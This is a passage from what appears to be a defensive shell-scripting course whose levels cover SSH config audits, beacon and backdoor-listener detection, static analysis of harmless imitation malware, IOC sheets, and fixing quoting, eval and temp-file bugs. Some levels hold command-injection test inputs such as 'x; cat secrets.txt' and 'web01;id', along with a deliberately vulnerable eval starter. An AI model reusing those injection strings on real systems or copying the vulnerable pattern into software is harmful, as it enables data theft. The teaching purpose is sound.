check_no X11Forwarding no

tries=$(value MaxAuthTries 6)
if [ "$tries" -le 4 ]; then echo "PASS MaxAuthTries=$tries"; else echo "FAIL MaxAuthTries=$tries"; fi
```

## hints

- `grep -iE "^[[:space:]]*PermitRootLogin[[:space:]]+"` finds the keyword at the start of a line in any case, and skips `#PermitRootLogin` comments.
- `head -1` keeps the first match, because sshd uses the first value it reads.
- `${found:-$2}` uses the default when nothing was found.
- A small helper function for the four "must be no" settings keeps the script short.

## debrief

The "first value wins" rule catches people out: appending `PasswordAuthentication no` to the end of a file that already says `yes` changes nothing. `sshd -T` prints the effective configuration and is the authoritative check on a live host.

## check

- case main: A drifted config
- case empty: All defaults

@@@ level sh-65
title: Who can be root?
act: 5
concepts: groups, joining files, sort -u
read: linux-accounts, bash-awk

## brief

Several roads lead to root. From these files, list every account that has one, in alphabetical order, with **all** its reasons joined by commas:

```text
ana sudo-group
root uid-0
svc uid-0,sudo-rule
```

Give the reasons in this order:

- `uid-0`: the user ID (third field) in `passwd` is 0
- `sudo-group`: listed as a member of `sudo` or `wheel` in `group` (the fourth field, with commas between names)
- `sudo-rule`: the account's name is the first word of a line in `sudoers`. Ignore comments, `Defaults`, and lines that start with `%`, which are groups

## files

```file passwd
root:x:0:0:root:/root:/bin/bash
ana:x:1000:1000::/home/ana:/bin/bash
ben:x:1001:1001::/home/ben:/bin/bash
svc:x:0:1002::/srv:/bin/sh
```

```file group
root:x:0:
sudo:x:27:ana
staff:x:50:ben,ana
```

```file sudoers
# local rules
Defaults env_reset
%sudo ALL=(ALL:ALL) ALL
svc ALL=(ALL) NOPASSWD: ALL
```

```file passwd case=wheel
root:x:0:0:root:/root:/bin/bash
cat:x:1000:0::/home/cat:/bin/bash
dan:x:1001:1001::/home/dan:/bin/bash
eve:x:10:1002::/home/eve:/bin/bash
```

```file group case=wheel
wheel:x:10:dan,cat
nosudo:x:28:eve
```

```file sudoers case=wheel
#eve ALL=(ALL) ALL
Defaults:eve !authenticate
dan ALL=(root) /usr/bin/less
```

## starter

```bash starter
#!/bin/bash
awk -F: '$3 == 0 { print $1 }' passwd
```

## solution

```bash solution
#!/bin/bash
{
  awk -F: '$3 == 0 { print $1, 1, "uid-0" }' passwd
  awk -F: '$1 == "sudo" || $1 == "wheel" { n = split($4, names, ","); for (i = 1; i <= n; i++) print names[i], 2, "sudo-group" }' group
  awk 'NF && !/^(#|%|Defaults)/ { print $1, 3, "sudo-rule" }' sudoers
} | sort -u | awk '
  $1 != last { if (last) print last, why; last = $1; why = $3; next }
  { why = why "," $3 }
  END { if (last) print last, why }
'
```

## hints

- Make three small lists of `name number reason`, where the number is 1, 2 or 3. Sorting then puts the reasons in order.
- In awk, `split($4, names, ",")` cuts up the member list.
- Put the three commands inside `{ }` and pipe the lot into `sort -u`.
- A last awk joins lines that share a name. Remember the name before, and print it when it changes.

## debrief

`svc` is the worrying one. It is not called root, but with user ID 0 it **is** root. And `dan` may only run `less`, but `less` can open a shell.

## check

- case main: Three roads
- case wheel: Comments, lookalike groups and user ID 10

@@@ level sh-66
title: Regular as clockwork
act: 5
concepts: beacons, gaps between times, awk arrays
read: bash-awk, malware-iocs

## brief

Malware often calls home on a timer. Each line of `conn.log` is `seconds destination`, in time order.

For each destination with **at least 4** connections, look at the gaps between them. If the longest gap is no more than **5 seconds** longer than the shortest, print it with the average gap, rounded down:

```text
203.0.113.50 every 60s (5 connections)
```

Sort the output.

## files

```file conn.log
1000 203.0.113.50
1003 10.0.0.8
1060 203.0.113.50
1070 10.0.0.8
1072 10.0.0.8
1121 203.0.113.50
1179 203.0.113.50
1200 10.0.0.8
1240 203.0.113.50
1300 192.0.2.10
1360 192.0.2.10
1420 192.0.2.10
```

```file conn.log case=two
0 198.51.100.4
10 192.0.2.77
300 198.51.100.4
310 192.0.2.77
605 198.51.100.4
610 192.0.2.77
905 198.51.100.4
916 192.0.2.77
```

## starter

```bash starter
#!/bin/bash
awk '{ count[$2]++ } END { for (d in count) print d, count[d] }' conn.log | sort
```

## solution

```bash solution
#!/bin/bash
awk '
  $2 in last {
    gap = $1 - last[$2]
    if (!($2 in min) || gap < min[$2]) min[$2] = gap
    if (gap > max[$2]) max[$2] = gap
  }
  !($2 in first) { first[$2] = $1 }
  { last[$2] = $1; count[$2]++ }
  END {
    for (d in count)
      if (count[d] >= 4 && max[d] - min[d] <= 5)
        printf "%s every %ds (%d connections)\n", d, int((last[d] - first[d]) / (count[d] - 1)), count[d]
  }
' conn.log | sort
```

## hints

- Keep the last time for each destination. The gap is this time minus that one.
- Keep the shortest and longest gap for each destination too.
- 5 connections have 4 gaps. The average is the last time minus the first, divided by the number of gaps.

## debrief

Better malware adds **jitter**: it waits a random bit longer each time to look less like a machine. That is why the rule allows a few seconds, and why real tools allow far more.

## check

- case main: One beacon among ordinary traffic
- case two: A gap of exactly 5 and one of 6

@@@ level sh-19
title: New listeners
act: 5
concepts: sed -E capture groups, sort -u, comm
read: bash-sed, bash-pipes

## brief

A backdoor often means a new listening port. `listeners.txt` is the output of `ss -tlnp` on the server now; `baseline.txt` lists the `port process` pairs that should be listening, one per line.

Extract a `port process` pair from each listener (the port is the number after the last `:` in the local address, the process is the first name inside `users:(("...`), drop duplicates, and compare with the baseline:

```text
NEW 4444 nc
GONE 631 cupsd
```

Print all `NEW` lines, then all `GONE` lines, each in `sort` order. If nothing changed, print `No changes`.

## files

```file listeners.txt
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN 0      5            0.0.0.0:4444      0.0.0.0:*     users:(("nc",pid=3310,fd=3))
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=901,fd=6),("nginx",pid=902,fd=6))
LISTEN 0      128             [::]:22           [::]:*     users:(("sshd",pid=812,fd=4))
```

```file baseline.txt
22 sshd
80 nginx
631 cupsd
```

```file listeners.txt case=same
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=901,fd=6))
LISTEN 0      5          127.0.0.1:631       0.0.0.0:*     users:(("cupsd",pid=640,fd=7))
```

## starter

```bash starter
#!/bin/bash
# Turn each listener line into "port process".
tail -n +2 listeners.txt
```

## solution

```bash solution
#!/bin/bash
current=$(tail -n +2 listeners.txt | sed -E 's/^[A-Z]+ +[0-9]+ +[0-9]+ +[^ ]*:([0-9]+) .*users:\(\("([^"]+)".*/\1 \2/' | sort -u)
expected=$(sort -u baseline.txt)
new=$(comm -13 <(echo "$expected") <(echo "$current"))
gone=$(comm -23 <(echo "$expected") <(echo "$current"))
if [ -z "$new" ] && [ -z "$gone" ]; then
  echo "No changes"
  exit 0
fi
[ -n "$new" ] && echo "$new" | sed 's/^/NEW /'
[ -n "$gone" ] && echo "$gone" | sed 's/^/GONE /'
exit 0
```

## hints

- `tail -n +2` skips the header line.
- A capture group in `sed -E` is reused as `\1`: `s/.*:([0-9]+) .*users:\(\("([^"]+)".*/\1 \2/` keeps the port and the first process name. Escape the literal brackets.
- `sort -u` sorts and drops duplicates (sshd listens on IPv4 and IPv6).
- `comm -13 a b` prints lines only in `b`; `comm -23 a b` prints lines only in `a`. Both files must be sorted the same way.

## debrief

Port 4444 with `nc` behind it is about as loud as a backdoor gets, but the method is the point: snapshot, compare with a baseline, investigate the difference. Configuration drift and new listeners are what host monitoring tools alert on.

## check

- case main: A new listener
- case same: Nothing changed

@@@ level sh-33
title: What is it really?
act: 6
concepts: magic bytes, case, cut
read: malware-safety, malware-static

## brief

Welcome to the malware lab. Every sample here is **made up and harmless**. The methods are the real ones.

A file's name can lie, but its first bytes rarely do. Each line of `samples.txt` is `<name> <first bytes in hex>`. Work out the real type:

| Starts with | Type |
| --- | --- |
| `4d5a` | `exe` |
| `7f454c46` | `elf` |
| `504b0304` | `zip` |
| `25504446` | `pdf` |
| `2321` | `script` |
| anything else | `unknown` |

Print `<name>: <type>`, adding ` MISMATCH` when the name ends in `.pdf`, `.jpg` or `.txt` and the type is `exe`, `elf` or `script`.

## files

```file samples.txt
invoice.pdf 4d5a9000030000000400
manual.pdf 255044462d312e370a25
update 7f454c46020101000000
photo.jpg ffd8ffe000104a464946
```

```file samples.txt case=more
notes.txt 23212f62696e2f7368
notes.zip 504b03041400
run.sh 23212f62696e2f7368
odd.jpg 7F454C4602
short.txt 4d
a4d5a.bin 004d5a
```

## starter

```bash starter
#!/bin/bash
while read -r name bytes; do
  case $bytes in
    4d5a*) type=exe ;;
  esac
  echo "$name: $type"
done < samples.txt
```

## solution

```bash solution
#!/bin/bash
while read -r name bytes; do
  case ${bytes,,} in
    4d5a*) type=exe ;;
    7f454c46*) type=elf ;;
    504b0304*) type=zip ;;
    25504446*) type=pdf ;;
    2321*) type=script ;;
    *) type=unknown ;;
  esac
  note=
  case $name.$type in
    *.pdf.exe | *.jpg.exe | *.txt.exe | *.pdf.elf | *.jpg.elf | *.txt.elf | *.pdf.script | *.jpg.script | *.txt.script)
      note=" MISMATCH" ;;
  esac
  echo "$name: $type$note"
done < samples.txt
```

## hints

- Set the type on **every** pass. Otherwise a file inherits the type of the line before it.
- `${bytes,,}` makes the hex lower case.
- Two tests joined with `&&` find a mismatch: `[[ $name =~ \.(pdf|jpg|txt)$ && $type =~ ^(exe|elf|script)$ ]]`.
- The pattern `4d5a*` only matches at the start.

## debrief

These are called magic bytes, and the `file` command knows thousands of them. On a real file, `xxd -l 8 sample` shows the first eight. A picture that starts like a program is worth a very close look.

## check

- case main: One impostor
- case more: Capitals, short files and honest scripts

@@@ level sh-34
title: Hidden in hex
act: 6
concepts: xxd -r -p, strings, grep
read: malware-static, bash-encoding

## brief

`dump.txt` is a hex dump of a sample: an offset, a colon, hex bytes in pairs, then a comment after `;`. Rebuild the bytes and print the readable strings of **8 or more** characters.

After the strings, print `url: ` for each string that contains `http`, with `http` turned into `hxxp` and every `.` into `[.]`:

```text
loader started
http://cdn.example/a
url: hxxp://cdn[.]example/a
```

## files

```file dump.txt
0000: 01 02 00 6c 6f 61 64 65 72 20 73 74 ; row 0
000c: 61 72 74 65 64 00 9a ff 00 73 68 6f ; row 1
0018: 72 74 00 68 74 74 70 3a 2f 2f 63 64 ; row 2
0024: 6e 2e 65 78 61 6d 70 6c 65 2f 61 00 ; row 3
0030: 81 00 07 77 61 69 74 69 6e 67 20 66 ; row 4
003c: 6f 72 20 74 69 6d 65 72 00 ; row 5
```

```file dump.txt case=quiet
0000: ff d8 00 6e 6f 74 68 69 6e 67 20 74 ; row 0
000c: 6f 20 73 65 65 20 68 65 72 65 00 90 ; row 1
0018: 90 74 69 6e 79 00 ; row 2
```

## starter

```bash starter
#!/bin/bash
cut -d: -f2 dump.txt
```

## solution

```bash solution
#!/bin/bash
found=$(cut -d: -f2 dump.txt | cut -d';' -f1 | xxd -r -p | strings -n 8)
echo "$found"
echo "$found" | grep http | sed 's/http/hxxp/g; s/\./[.]/g; s/^/url: /'
exit 0
```

## hints

- Take the middle column: cut at `:` for the second part, then at `;` for the first.
- `xxd -r -p` turns plain hex back into bytes, and ignores spaces.
- `strings -n 8` prints readable runs of at least eight characters.
- In `sed`, a dot has to be escaped: `s/\./[.]/g`.

## debrief

One pipeline takes you from a hex dump to an address you can block. Nothing in the sample ran. The bytes were only read, turned into text and searched.

## check

- case main: A sample with an address
- case quiet: A sample without one

@@@ level sh-35
title: Layer cake
act: 6
concepts: while, base64 -d, counting
read: malware-static, bash-encoding

## brief

Some samples wrap their settings in Base64 again and again, hoping that you give up. `blob.txt` holds text that was encoded an unknown number of times. The original contains `server=`.

Keep decoding until you see `server=`, then print the number of layers and each setting on its own line, with dots defanged as `[.]`:

```text
layers: 4
server=relay[.]example
port=8443
```

If 10 layers are not enough, or the text stops being valid Base64, print `gave up` and exit with status 1.

## files

```file blob.txt
V1hwS1YyVlhVblJXYm14UlYwVndjMWxyWkVkT1ZYaDBWbXBTV2xaNlJqTlphMlJXV2pKT1NFOVliR3RTUkVFd1ZHdFNVbVZyVG01UVZEQTk=
```

```file blob.txt case=one
c2VydmVyPTIwMy4wLjExMy44MCBwb3J0PTUzCg==
```

```file blob.txt case=junk
this is not base64 at all!
```

## starter

```bash starter
#!/bin/bash
text=$(cat blob.txt)
echo "$text" | base64 -d
```

## solution

```bash solution
#!/bin/bash
text=$(cat blob.txt)
layers=0
while [[ $text != *server=* ]]; do
  if ((layers == 10)) || ! text=$(echo "$text" | base64 -d 2>/dev/null); then
    echo "gave up"
    exit 1
  fi
  layers=$((layers + 1))
done
echo "layers: $layers"
for setting in $text; do
  echo "${setting//./[.]}"
done
```

## hints

- `while [[ $text != *server=* ]]; do` repeats until the word appears.
- `text=$(echo "$text" | base64 -d)` peels off one layer.
- `base64 -d` fails on bad input, so you can test it: `if ! text=$(...); then`.
- Always limit a loop like this. A counter stops it running for ever.
- `${setting//./[.]}` replaces every dot.

## debrief

Base64 hides text from a quick glance and nothing more. The limit on the loop matters: samples are sometimes built to keep an automatic tool busy for ever.

## check

- case main: Several layers
- case one: A single layer
- case junk: Not Base64 at all
- exit junk 1

@@@ level sh-36
title: Read the trick
act: 6
concepts: ${v:pos:len}, eval-free parsing
read: malware-safety, bash-strings

## brief

`sample.txt` is a harmless imitation of a script that hides words by picking letters out of a string. **Do not run it**: read it.

It has one line `k=<letters>`, then lines such as `w1=${k:3:1}${k:0:2}`. Each `${k:POS:LEN}` means `LEN` characters of `k`, starting at `POS`. A line may also contain plain text.

Work out each word and print it as `w1 = <text>`. Ignore any other line.

## files

```file sample.txt
# imitation script, for analysis practice only
k=axmple.updtn/o
w1=${k:7:1}${k:8:2}${k:0:1}te
w2=${k:6:1}e${k:1:1}${k:0:1}${k:2:4}
w3=${k:12:1}${k:11:1}${k:13:1}${k:10:1}e.txt
run $w1$w2$w3
```

```file sample.txt case=second
k=0123456789abc
echo hello
part=${k:10:3}-${k:0:10}
none=plain
```

## starter

```bash starter
#!/bin/bash
k=
while IFS= read -r line; do
  if [[ $line == k=* ]]; then
    k=${line#k=}
  fi
done < sample.txt
echo "$k"
```

## solution

```bash solution
#!/bin/bash
k=
piece='\$\{k:([0-9]+):([0-9]+)\}'
while IFS= read -r line; do
  if [[ $line == k=* ]]; then
    k=${line#k=}
  elif [[ $line =~ ^([a-z0-9]+)=(.*)$ ]]; then
    name=${BASH_REMATCH[1]}
    text=${BASH_REMATCH[2]}
    while [[ $text =~ $piece ]]; do
      found=${BASH_REMATCH[0]}
      letters=${k:BASH_REMATCH[1]:BASH_REMATCH[2]}
      text=${text/"$found"/$letters}
    done
    echo "$name = $text"
  fi
done < sample.txt
```

## hints

- `[[ $line =~ ^([a-z0-9]+)=(.*)$ ]]` splits a line. The parts land in `BASH_REMATCH[1]` and `BASH_REMATCH[2]`.
- Keep a pattern with special characters in a variable, and leave it unquoted after `=~`.
- While the text still holds a `${k:POS:LEN}`, swap the first one for its letters.
- `${k:3:1}` takes one character from position 3. The numbers can be variables.

## debrief

Slicing letters out of a string is one of the most common ways to hide a command in shell malware. The quick way to read it is to run it with `eval`, which is just what its author hopes for. Ten more minutes of parsing keeps you safe.

## check

- case main: Three hidden words
- case second: Plain text mixed in
- forbid /\b(eval|source)\b/: Do not run the sample. Read it as text.

@@@ level sh-67
title: Written backwards
act: 6
concepts: rev, tr, base64, layers
read: bash-encoding, malware-static

## brief

Each line of `samples.txt` is `name method text`. The text has been hidden in one of four ways:

- `rev`: written backwards
- `rot13`: every letter moved 13 places along
- `b64`: Base64
- `revb64`: Base64, **then** written backwards

Decode each one. Print the name and the text, and make any address safe to paste by changing `http` to `hxxp`:

```text
a.js hxxp://bad.example/x
```

An unknown method prints `name ?`.

## files

```file samples.txt
a.js rev x/elpmaxe.dab//:ptth
b.vbs rot13 uggc://onq.rknzcyr/l
c.ps1 b64 aHR0cDovL2JhZC5leGFtcGxlL3o=
```

```file samples.txt case=layers
d.hta revb64 =c3LlxGctFGel5CZhJ2LvoDc0RHa
e.bat zip UEsDBA
f.lnk rot13 cbjrefuryy -j uvqqra
```

## starter

```bash starter
#!/bin/bash
while read -r NAME METHOD TEXT; do
  echo "$NAME $TEXT"
done < samples.txt
```

## solution

```bash solution
#!/bin/bash
while read -r NAME METHOD TEXT; do
  case $METHOD in
    rev) PLAIN=$(echo "$TEXT" | rev) ;;
    rot13) PLAIN=$(echo "$TEXT" | tr 'A-Za-z' 'N-ZA-Mn-za-m') ;;
    b64) PLAIN=$(echo "$TEXT" | base64 -d) ;;
    revb64) PLAIN=$(echo "$TEXT" | rev | base64 -d) ;;
    *) PLAIN='?' ;;
  esac
  echo "$NAME ${PLAIN//http/hxxp}"
done < samples.txt
```

## hints

- A `case` on `$METHOD` keeps the four ways apart.
- `rev` turns a line round, and `base64 -d` decodes.
- For rot13, `tr 'A-Za-z' 'N-ZA-Mn-za-m'` swaps the two halves of the alphabet.
- To undo two layers, take off the **last** one first.

## debrief

A Base64 text that starts with `=` is a giveaway. The `=` belongs at the end, so someone has written it backwards.

## check

- case main: One layer each
- case layers: Two layers, an unknown one and spaces

@@@ level sh-37
title: Indicator sheet
act: 6
concepts: grep -oE, sort -u, sed
read: malware-iocs, bash-grep, bash-sed

## brief

Turn an analyst's notes into an indicator sheet. From `notes.txt`, collect:

- `ip`: IPv4 addresses, leaving out any that start with `10.` or `192.168.`
- `domain`: names ending in `.example`, in lower case
- `md5`: 32-digit hex hashes, in lower case (a longer hash is not an MD5)

Print each one once, sorted within its group, in that order of groups. Defang addresses and names by turning every `.` into `[.]`. End with `N indicators`.

```text
ip 198[.]51[.]100[.]7
domain cdn[.]example
2 indicators
```

## files

```file notes.txt
Sample 0873027b844ae38016b15b5e094e4e73 calls CDN.example and 198.51.100.7.
Lab machine 192.168.4.9 also resolved cdn.example and mail.relay.example.
Second run: 0873027B844AE38016B15B5E094E4E73, 203.0.113.12, 198.51.100.7
SHA-256 for the archive: 562470ccf5f1076038861e1e00291fbe227191037df55c9cd430ad22e30945fe
```

```file notes.txt case=quiet
Nothing left the lab. Only 10.0.0.5 and 10.9.8.7 were seen.
```

## starter

```bash starter
#!/bin/bash
grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' notes.txt
```

## solution

```bash solution
#!/bin/bash
sheet=$(
  grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' notes.txt | grep -vE '^(10|192\.168)\.' | sort -u | sed 's/\./[.]/g; s/^/ip /'
  grep -oiE '([a-z0-9-]+\.)+example' notes.txt | tr 'A-Z' 'a-z' | sort -u | sed 's/\./[.]/g; s/^/domain /'
  grep -oiwE '[0-9a-f]{32}' notes.txt | tr 'A-Z' 'a-z' | sort -u | sed 's/^/md5 /'
)
if [[ -n $sheet ]]; then
  echo "$sheet"
  echo "$(echo "$sheet" | wc -l) indicators"
else
  echo "0 indicators"
fi
```

## hints

- `grep -oE` prints only the part that matched.
- `grep -v` drops lines. Use it on the addresses to leave out the internal ranges.
- `grep -w` only accepts whole words, so 32 digits inside a longer hash do not count.
- `tr 'A-Z' 'a-z'` before `sort -u` merges names that differ only by case.
- `sed 's/^/ip /'` puts a label at the front of each line.

## debrief

Sheets like this feed firewalls and search tools, so duplicates and internal addresses do real harm. Blocking your own gateway because it was in the notes is a mistake people make once.

## check

- case main: Repeats, capitals and a longer hash
- case quiet: Nothing to report

@@@ level sh-38
title: Quarantine
act: 6
difficulty: boss
concepts: everything from the lab
read: malware-static, malware-iocs, bash-functions

## brief

A folder of unknown files needs sorting. The samples are harmless text. `known.txt` lists hashes as `<sha256> <family>`.

For each file in `inbox/`, in name order, work out a score:

- 50 if its SHA-256 is in `known.txt`
- 30 if it holds a run of 40 or more Base64 characters (`A-Z a-z 0-9 + /`)
- 20 if it mentions a name ending in `.example`
- 20 if its name has a double ending: `.pdf`, `.docx` or `.jpg`, then another ending

Print a line for each file, with the family in brackets when it is known:

```text
invoice.pdf.txt 120 quarantine (cratefly)
meeting notes.txt 0 keep
```

The action is `quarantine` from 50, `review` from 20, otherwise `keep`. **Move** quarantined files into `vault/`, which may not exist yet, adding `.locked` to the name. End with `N quarantined, M to review`.

Leave `known.txt` and the other files alone. File names can contain spaces.

## files

```file known.txt
b2583b4b36d7fef66bc1e4a44c058f92c2ce8b92cccffebb644fc0039ee88ac1 cratefly
50a13a43553708758c7f0ac54dcc9f901a01c97029c89e02e47d5c790522fccb dustmoth
```

```file inbox/invoice.pdf.txt
Invoice 1042
blob=dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA==
ask billing.example
```

```file "inbox/meeting notes.txt"
Room 4 at ten. Bring the rota.
```

```file inbox/run.txt
settings=dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA==
```

```file inbox/links.txt
See wiki.example for the guide.
```

```file inbox/holiday.jpg.txt case=second
dGhpcyB0ZXh0IGlzIG9ubHkgaGVyZSB0byBiZSBsb25nIGVub3VnaA==
```

```file inbox/all.txt case=second
plain
```

## starter

```bash starter
#!/bin/bash
for path in inbox/*; do
  name=${path##*/}
  hash=$(sha256sum "$path" | cut -d' ' -f1)
  echo "$name $hash"
done
```

## solution

```bash solution
#!/bin/bash
declare -A family
while read -r hash name; do
  family[$hash]=$name
done < known.txt

quarantined=0 review=0
mkdir -p vault
for path in inbox/*; do
  name=${path##*/}
  hash=$(sha256sum "$path" | cut -d' ' -f1)
  known=${family[$hash]:-}
  score=0
  [[ -n $known ]] && score=$((score + 50))
  grep -qE '[A-Za-z0-9+/]{40}' "$path" && score=$((score + 30))
  grep -qE '[A-Za-z0-9-]+\.example' "$path" && score=$((score + 20))
  [[ $name =~ \.(pdf|docx|jpg)\.[^.]+$ ]] && score=$((score + 20))

  action=keep
  if ((score >= 50)); then
    action=quarantine
    quarantined=$((quarantined + 1))
    mv "$path" "vault/$name.locked"
  elif ((score >= 20)); then
    action=review
    review=$((review + 1))
  fi
  echo "$name $score $action${known:+ ($known)}"
done
echo "$quarantined quarantined, $review to review"
```

```bash tail
echo "--- after"
find inbox vault -type f | sort
```

## hints

- Load `known.txt` into an associative array first: hash to family.
- `grep -q` prints nothing and only sets the exit status, which suits `&&`.
- `[[ $name =~ \.(pdf|docx|jpg)\.[^.]+$ ]]` finds a double ending.
- `mkdir -p vault` succeeds even if the folder exists.
- `${known:+ ($known)}` adds the brackets only when there is a family.
- Quote every path. One of the names has a space in it.

## debrief

Real mail gateways work on the same lines: known hashes first, then clues that add up. Moving a file and renaming it so that nothing opens it by accident is what quarantine means. Nobody deletes evidence.

## check

- case main: Four files, one known
- case second: Two more files

@@@ level sh-16
title: Quote everything
act: 7
concepts: word splitting, globs, "$f", --
read: bash-quoting, vuln-shell-quoting

## brief

The nightly job copies every report into `backup/`. It was written with `for f in $(ls reports)` and unquoted variables, so the file `q1 summary.txt` becomes two words, and a name with `*` in it expands to other files.

Rewrite it so every file is copied under its exact name and reported as `copied <name>`. Loop over the glob `reports/*` and quote every variable. The checker lists `backup/` afterwards.

## files

```file "reports/q1 summary.txt"
Q1 numbers
```

```file reports/q2.txt
Q2 numbers
```

```file "reports/[draft] q3.txt" case=nasty
draft
```

```file reports/*.txt case=nasty
literal star
```

```file reports/-v case=nasty
dash
```

## starter

```bash starter
#!/bin/bash
mkdir -p backup
for f in $(ls reports); do
  cp reports/$f backup/
  echo "copied $f"
done
```

## solution

```bash solution
#!/bin/bash
mkdir -p backup
for f in reports/*; do
  [ -e "$f" ] || continue
  name=${f#reports/}
  cp -- "$f" "backup/$name"
  echo "copied $name"
done
```

```bash tail
echo "--- backup/"
ls backup
```

## hints

- `for f in reports/*` hands you each path as one word, spaces and all.
- Quote every use: `cp -- "$f" "backup/$name"`. `--` tells `cp` that nothing after it is an option, which matters for a file called `-v`.
- `${f#reports/}` strips the folder prefix to get the bare name.
- `[ -e "$f" ] || continue` skips the literal `reports/*` you get when the folder is empty.

## debrief

Unquoted expansion turns file names into code: spaces split them, `*` and `[` expand them, and a leading `-` turns them into options. The same bug in a cleanup script (`rm $f`) has deleted far more than intended. ShellCheck (SC2086, SC2045) flags every case in this level.

## check

- case main: Spaces in names
- case nasty: Brackets, stars and dashes
- forbid /\$\(ls/: Loop over a glob instead of parsing ls.

@@@ level sh-17
title: Eval is evil
act: 7
concepts: eval, input validation, printf
read: bash-quoting, vuln-command-injection

## brief

`greet.sh NAME` is run by a web hook with a name taken from a form. It uses `eval`, so the name is executed as code: `x; cat secrets.txt` prints the secrets file. Try it with **Run**.

Rewrite the script:

- accept only names of 1 to 32 letters, digits, `_` or `-`; anything else prints `invalid name` and exits with status 1
- print `Hello, NAME` with `printf`, never `eval`

## files

```file secrets.txt
DB_PASSWORD=Sup3rS3cretDBpass
```

```args case=main
x; cat secrets.txt
```

```args case=normal
ana_ruiz
```

```args case=subshell
$(cat secrets.txt)
```

```args case=empty
```

## starter

```bash starter
#!/bin/bash
# greet.sh NAME
eval "echo Hello, $1"
```

## solution

```bash solution
#!/bin/bash
name=$1
if [[ ! $name =~ ^[A-Za-z0-9_-]{1,32}$ ]]; then
  echo "invalid name"
  exit 1
fi
printf 'Hello, %s\n' "$name"
```

## hints

- `[[ $name =~ ^[A-Za-z0-9_-]{1,32}$ ]]` is true only when the whole name matches.
- `printf 'Hello, %s\n' "$name"` prints the value as data; nothing in it is run.
- An empty name fails the `{1,32}` length rule.

## debrief

`eval` with any outside input is command injection (CWE-78) waiting to happen; so are `bash -c "$input"`, backticks and unquoted `$( )`. Validate against an allow-list, and pass values as arguments or `printf` data rather than splicing them into code.

## check

- case main: An injection attempt
- case normal: A normal name
- case subshell: Command substitution
- case empty: No name
- forbid /\beval\b/: Remove eval entirely.

@@@ level sh-68
title: Only what you expect
act: 7
concepts: input validation, allow lists, =~
read: bash-tests, vuln-command-injection

## brief

A web page passes a host name and a count to your script, which builds a `ping` command. Check both before you use them.

- `HOST` may have letters, digits, dots and dashes only. It must start with a letter or a digit, and be at most 63 characters long
- `COUNT` must be a whole number from 1 to 10, with no zeros in front

If both are fine, print `ping -c COUNT -- HOST`. If not, print `refused: host` or `refused: count` (check the host first) and exit with status 1.

## files

```args case=main
web01.example
3
```

```args case=chained
web01;id
3
```

```args case=option
-f
3
```

```args case=lines
web01
3
rm
```

```args case=count
web01
010
```

```args case=eleven
web01
11
```

```args case=empty
```

## starter

```bash starter
#!/bin/bash
HOST=$1
COUNT=$2

case $HOST in
  *";"*) echo "refused: host"; exit 1 ;;
esac

echo "ping -c $COUNT -- $HOST"
```

## solution

```bash solution
#!/bin/bash
HOST=$1
COUNT=$2

if [[ ! $HOST =~ ^[A-Za-z0-9][A-Za-z0-9.-]*$ ]] || ((${#HOST} > 63)); then
  echo "refused: host"
  exit 1
fi
if [[ ! $COUNT =~ ^([1-9]|10)$ ]]; then
  echo "refused: count"
  exit 1
fi

echo "ping -c $COUNT -- $HOST"
```

## hints

- Do not list the bad characters: you will miss one. Say what is allowed, and refuse the rest.
- `[[ $HOST =~ ^[A-Za-z0-9][A-Za-z0-9.-]*$ ]]` checks the whole name.
- `${#HOST}` is its length.
- The numbers 1 to 10 are `^([1-9]|10)$`.

## debrief

`-f` has no strange characters in it, but `ping` would read it as an option. That is why the first character has its own rule, and why `--` is there as well.

## check

- case main: A good request
- case chained: A second command
- case option: A name that is really an option
- case lines: An extra argument
- case count: Zeros in front
- case eleven: One too many
- case empty: Nothing at all
- exit chained 1
- exit option 1
- exit count 1
- exit eleven 1
- exit empty 1

@@@ level sh-18
title: Safe temp files
act: 7
concepts: mktemp, trap, cleanup
read: bash-tempfiles, vuln-tempfiles

## brief

This report job writes its working data to `/tmp/report.txt`. A fixed name in a shared folder is a gift to a local attacker: they can create that file (or a symlink with that name) first and read, or redirect, what you write.

Keep the output identical, but:

- create the working file with `mktemp`
- remove it on exit with `trap 'rm -f "$tmp"' EXIT`

The report lists failed logins per user, busiest first:

```text
root 3
oracle 1
```

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for root from 198.51.100.23 port 40022 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Accepted password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=other
Mar 15 01:00:00 web01 sshd[1]: Failed password for invalid user admin from 192.0.2.9 port 1 ssh2
Mar 15 01:00:01 web01 sshd[2]: Failed password for invalid user admin from 192.0.2.9 port 2 ssh2
Mar 15 01:00:02 web01 sshd[3]: Failed password for deploy from 192.0.2.9 port 3 ssh2
```

## starter

```bash starter
#!/bin/bash
grep "Failed password" auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) .*/\2/' > /tmp/report.txt
sort /tmp/report.txt | uniq -c | sort -k1,1nr -k2,2 | awk '{print $2, $1}'
rm /tmp/report.txt
```

## solution

```bash solution
#!/bin/bash
tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
grep "Failed password" auth.log | sed -E 's/.*Failed password for (invalid user )?([^ ]+) .*/\2/' > "$tmp"
sort "$tmp" | uniq -c | sort -k1,1nr -k2,2 | awk '{print $2, $1}'
```

## hints

- `tmp=$(mktemp)` creates a new, uniquely named file only you can read, and stores its path.
- `trap 'rm -f "$tmp"' EXIT` runs the clean-up however the script ends, even after an error.
- Use `"$tmp"` everywhere the old script used `/tmp/report.txt`.

## debrief

